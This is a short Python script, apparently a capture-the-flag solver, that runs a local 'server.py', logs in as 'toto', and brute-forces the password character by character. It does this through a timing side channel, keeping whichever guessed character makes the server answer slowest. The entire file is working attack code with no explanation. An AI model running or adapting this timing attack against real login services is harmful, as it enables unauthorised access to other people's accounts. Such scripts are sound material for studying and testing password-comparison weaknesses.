from subprocess import Popen, STDOUT, PIPE
from time import time

server = Popen('python server.py', shell=True, stdin=PIPE, stdout=PIPE, stderr=STDOUT)
rx, tx = server.stdin, server.stdout

print(tx.readline())
print(tx.readline())
rx.write(b'toto\n')
rx.flush()

passwd = b''

while True:
    dmax, imax = 0, 0
    for i in range(30, 128):
        if i == 92 or i == 96:
            continue

        tx.readline()
        rx.write(passwd + chr(i).encode('ascii') + b'\n')
        before = time()
        rx.flush()
        ret = tx.readline().decode('ascii').strip('\n')
        after = time()
        delta = after - before
        if delta > dmax:
            dmax, imax = delta, i
        if ret != "Wrong password!":
            print(passwd + chr(i).encode('ascii'))
    passwd += chr(imax).encode('ascii')
    print(passwd)